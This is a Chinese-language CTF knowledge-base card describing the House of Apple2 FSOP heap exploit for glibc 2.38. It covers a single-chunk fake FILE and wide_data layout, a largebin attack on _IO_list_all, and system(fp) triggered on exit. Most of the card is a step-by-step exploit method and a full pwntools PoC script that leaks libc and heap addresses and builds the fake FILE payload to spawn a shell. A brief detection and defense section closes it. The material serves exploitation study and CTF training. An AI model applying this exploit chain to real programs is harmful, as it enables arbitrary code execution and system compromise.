---
id: binary-pwn-heap-house-of-apple2-glibc238-single-chunk-wide-data-alias
title: House of Apple2 glibc 2.38 单块收拢布局：_wide_data 复用 FILE 自身、一次 largebin attack 接 system(fp)
type: scenario
domain: binary
path: binary/pwn/heap
technique: house-of-apple2-glibc238-single-chunk-wide-vtable-alias
tags:
- pwn
- heap
- fsop
- house-of-apple2
- io-file
- wide-data
- largebin
- glibc238
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1156
  verified_at: '2026-12-13T12:41:30+08:00'
  notes: 已对照原文全文及9张图片核对：_IO_WDOALLOCATE宏展开、_wide_vtable与__doallocate偏移0xe0与0x68、unsorted泄露、largebin改_IO_list_all、glibc238下flags 0xfbad1880仍进入wdoallocbuf的反汇编与system调用均一致；与2.35基础卡的分支条件和单块布局差异理由成立
url: /docs/binary/pwn/heap/binary-pwn-heap-house-of-apple2-glibc238-single-chunk-wide-data-alias/
draft: false
kb_aliases:
- house of apple2 2.38
- 单块 house of apple2
- _wide_data 指向 FILE 自身
- wide_vtable 复用 vtable 槽
- _IO_wfile_overflow 2.38 分支
- flags ;sh; system
---

# 一句话结论

glibc 2.38 的堆题可以把 House of Apple2 的 fake `_IO_FILE_plus`、fake `_IO_wide_data` 与 fake `_wide_vtable` 收拢进同一个可控堆块：令 `_wide_data` 直接指向 FILE 自身（两者 `_wide_vtable`/`vtable` 槽都落在 +0xe0 附近），FILE+0xd8 放合法的 `_IO_wfile_jumps` 过主 vtable 校验，FILE+0xe0 放 `wide_vtable` 指针（取 `FILE+0xe8-0x68`），FILE+0xe8 放 `system`；`_flags` 用相邻块溢出写成 `0xfbad1880` 并紧跟 `;sh;`，`exit()` 时经 `_IO_flush_all → _IO_wfile_overflow → _IO_wdoallocbuf → *(wide_vtable+0x68)(fp)` 调用 `system(fp)` 拿 shell——整个伪造只占一个堆块，一次 largebin attack 即可。

# 原理

- **2.38 的进入条件**：`_IO_wfile_overflow` 先拒绝 `_flags & _IO_NO_WRITES`；随后在 `(flags & _IO_CURRENTLY_PUTTING) == 0 || _wide_data->_IO_write_base == NULL` 时进入缓冲区分配分支，其中 `_wide_data->_IO_write_base == 0` 就调用 `_IO_wdoallocbuf`。因此 `_flags` 即使带 `0x800`（CURRENTLY_PUTTING），只要 `_wide_data->_IO_write_base` 为 NULL 仍会走到 `_IO_wdoallocbuf`（gdb 反汇编表现为 `test ah,8; jne` 后再 `test rdx,rdx; jne`，rdx 为 0 时 call）。这比"必须先清 CURRENTLY_PUTTING"的旧表述更宽松，`0xfbad1880` 这类带 0x800 的 flags 也能用。
- **`_IO_wdoallocbuf` 的无校验调用**：它要求 `_wide_data->_IO_buf_base == 0` 且 `_flags & _IO_UNBUFFERED == 0`，然后执行宏 `_IO_WDOALLOCATE(fp)`，展开为 `*(fp->_wide_data->_wide_vtable + 0x68)(fp)`。主 vtable 有 `IO_validate_vtable` 范围校验，`_wide_vtable` 没有，这就是逃逸点；`__doallocate` 槽在 `_wide_vtable + 0x68`（偏移 104）。
- **同偏移收拢**：`_IO_FILE_plus` 的 vtable 在 +0xd8，`_IO_wide_data` 的 `_wide_vtable` 在 +0xe0。把 `_wide_data` 设为 `file_addr` 本身，则 FILE 的 +0xe0 同时就是 `_wide_data->_wide_vtable` 槽；把该槽写成 `file_addr + 0xe8 - 0x68`，再把 `system` 放在 +0xe8，即满足 `*(wide_vtable+0x68) = system`。于是 vtable 槽 (+0xd8)、`_wide_vtable` 槽 (+0xe0) 与 payload (+0xe8) 连续三个 qword 就组成完整的伪造区。
- **`_flags` 的补写**：如果写原语从堆块 user data（结构体 +0x10）开始，`_flags`（偏移 0）写不到；用相邻小块的堆溢出让写入越过边界，把 `p32(0xfbad1880) + b";sh;"` 覆盖到 fake FILE 起始处。`_flags` 取 `0xfbad1880`：含 magic `0xfbad0000`，不含 `_IO_NO_WRITES(0x8)` 与 `_IO_UNBUFFERED(0x2)`，满足上述分支；`system` 的参数 `fp` 指向该处，shell 把前 4 个不可打印字节当作失败命令、以分号分隔后执行 `sh`。
- **largebin attack 与回收**：把 largebin chunk 的 `bk_nextsize` 改成 `_IO_list_all - 0x20`，插入时 `bk_nextsize->fd_nextsize = victim`（+0x20）即把 `_IO_list_all` 写成 victim 地址；随后把 victim 的 fd/bk 复原并重新 `malloc` 回来，得到可写的 fake FILE 堆块。
- **触发时序**：fake FILE 的 `_mode` 置 `0xFFFFFFFF`（非正）、`_IO_write_base=0`、`_IO_write_ptr=1`，满足 `_IO_flush_all_lockp` 的刷新条件；`exit()`/main 返回进入 `_IO_flush_all`，按主 vtable 调到 `_IO_wfile_overflow`，再进入 wdoallocbuf 完成劫持。

# 触发条件

- glibc 2.38（或 `_IO_wfile_overflow` 为上述 OR 分支条件的相近版本），`_IO_FILE_plus`/`_IO_wide_data` 偏移与目标 libc 一致。
- 有 largebin attack 或等价任意写，能把 `_IO_list_all` 指向可控堆块；能泄露 libc 与 heap 基址。
- 能对 fake FILE 堆块从数据区开始写入，并能通过相邻块溢出（或提前 0x10 字节写、或调整 `_IO_list_all` 指向）补写 `_flags`。
- 程序退出路径会走到 `_IO_flush_all`（`exit()`、main 返回均可），`system` 可用。

# 利用步骤

1. **泄露**：构造 unsorted bin 中的大块（> tcache 上限，如 0x420/0x430），edit 首字节后 show 泄露 `main_arena` 指针得到 libc 基址；再 show 仍带 fd/bk 的大块泄露堆地址。
2. **largebin attack**：保留一个将被排序进 largebin 的 victim 块，改写其 `bk_nextsize = _IO_list_all - 0x20`；通过一次 malloc 触发排序，使 `_IO_list_all = victim`。
3. **回收 victim**：把 victim 的 fd/bk 改回 `main_arena` 合法值后 malloc 回来，得到 fake FILE 所在堆块 `file_addr`。
4. **计算布局**：`wide_data = file_addr`；`wide_vtable = file_addr + 0xe8 - 0x68`；`system` 放 `file_addr + 0xe8`。
5. **写 fake FILE（从 +0x10 开始）**：`_IO_read_end.._IO_buf_end` 清零（同时满足 `_wide_data->_IO_write_base=file+0x18=0`、`_IO_buf_base=file+0x30=0`）；`_fileno=2`、`_old_offset=-1`、锁指针指向合法 `_IO_stdfile_*_lock`、`_codecvt=0`；`_wide_data` 字段写 `file_addr`；`_mode=0xFFFFFFFF`；末尾在 +0xd8 写 `_IO_wfile_jumps`、+0xe0 写 `wide_vtable`、+0xe8 写 `system`。
6. **补 `_flags`**：用相邻小块的越界写把 `p32(0xfbad1880) + b";sh;"` 写到 `file_addr` 起始处。
7. **触发**：发送退出选项/让 main 返回，`_IO_flush_all` 刷新 fake FILE，`system(fp)` 执行 `;sh;`。

# PoC

```python
# 泄露 libc / heap（unsorted bin）
libc.address = u64(io.recvuntil(b'\x7F')[-6:].ljust(8, b'\x00')) - (libc.sym['main_arena'] + 96 + ord('a'))
heap_base    = u64(io.recv(6).ljust(8, b'\x00')) & ~0xFFF

# largebin attack：victim（chunk2）bk_nextsize 指向 _IO_list_all-0x20
edit(2, p64(0) * 3 + p64(libc.sym['_IO_list_all'] - 0x20))
free(0)
add(0, 0x408)                      # 触发排序，_IO_list_all = chunk2

# 回收 victim 后构造单块布局
file_addr        = heap_base + 0x6d0
IO_wide_data_addr = (file_addr + 0xd8 + 8) - 0xe0   # = file_addr
wide_vtable_addr  = (file_addr + 0xe8) - 0x68       # = file_addr + 0x80

fake_io  = p64(0) * 3              # _IO_read_end/_IO_read_base/_IO_write_base(含 wide_data+0x18=0)
fake_io += p64(1)                  # _IO_write_ptr
fake_io += p64(0) * 2              # _IO_write_end/_IO_buf_base(含 wide_data+0x30=0)
fake_io += p64(0) * 4              # _IO_buf_end.._markers
fake_io += p64(0)                  # _chain
fake_io += p32(2) + p32(0)         # _fileno/_flags2
fake_io += p64(0xFFFFFFFFFFFFFFFF) # _old_offset
fake_io += p16(0) + b"\x00" + b"\n" + p32(0)
fake_io += p64(libc.sym['_IO_2_1_stdout_'] + 0x1ea0)  # 合法 FILE 锁
fake_io += p64(0xFFFFFFFFFFFFFFFF) # _offset
fake_io += p64(0)                  # _codecvt
fake_io += p64(IO_wide_data_addr)  # _wide_data -> FILE 自身
fake_io += p64(0) * 3
fake_io += p32(0xFFFFFFFF)         # _mode 非正
fake_io += b"\x00" * 19
fake_io  = fake_io.ljust(0xD8 - 0x10, b'\x00')
fake_io += p64(libc.sym['_IO_wfile_jumps'])  # +0xd8 主 vtable（合法范围）
fake_io += p64(wide_vtable_addr)              # +0xe0 _wide_vtable
fake_io += p64(libc.sym['system'])            # +0xe8 *(wide_vtable+0x68)

edit(2, fake_io)
edit(1, p64(0) * 2 + p32(0xfbad1880) + b';sh;')   # 相邻块溢出补 _flags 与命令串
io.sendafter("choice:", "5")                       # exit -> _IO_flush_all -> system(fp)
```

# 变体与关联

- 基础卡：[[binary-pwn-heap-house-of-apple2-source-analysis-largebin-system]]（glibc 2.35 的通用 House of Apple2：fake `_wide_data`/`_wide_vtable` 分块放置、条件表述为需清 CURRENTLY_PUTTING）；本卡增量是 2.38 的 OR 分支条件与"`_wide_data` 复用 FILE 自身"的单块收拢布局。
- 版本近邻：[[binary-pwn-heap-glibc239-largebin-apple2-tcache-encryption-libc-highbyte]]（2.39 的 tcache 加密/高位随机化适配）、[[binary-pwn-heap-house-of-apple2-known-mmap-wide-data-no-heap-leak]]（无 heap 泄露时用 mmap 区放 `_wide_data`）。
- 变体：`system` 可换 `setcontext+61`/magic gadget 做栈迁移 ORW；`_flags` 可改为让 `_IO_list_all` 指向"结构体前方 0x10 字节可控"的地址来直接写入；命令串也可放 `_shortbuf` 等 fp 内偏移并用 `;sh;` 前缀兼容垃圾字节。
- 边界：glibc 版本偏移/分支不符（如 2.39 对 `rdx` 的控制受限）、`_IO_wfile_jumps` 不在合法 vtable 段、`_mode`/flags 不满足 `_IO_flush_all_lockp`、无堆溢出补 `_flags` 且写原语无法覆盖结构体头部时，该布局失效。

# 检测与防御

- 检测：`_IO_list_all` 指向堆、主 vtable 为 `_IO_wfile_jumps` 但 `_wide_vtable` 指向堆内、`_mode` 异常为 0xFFFFFFFF、退出时 `_IO_wdoallocbuf` 间接调用 `system`；堆上出现 `0xfbad` 魔数紧跟 `;sh;` 的畸形 FILE。
- 防御：使用带 FSOP 缓解的最新 glibc；Full RELRO/PIE 不阻断此链，必须从堆漏洞入手（消除 UAF/溢出）；生产程序避免不受控的 `exit()` 刷新与不可信堆块。
- 加固：堆隔离/CFI、监控异常 `_IO_list_all` 写与宽字符 vtable 调用；对 setuid/常驻服务启用 seccomp 限制 execve。
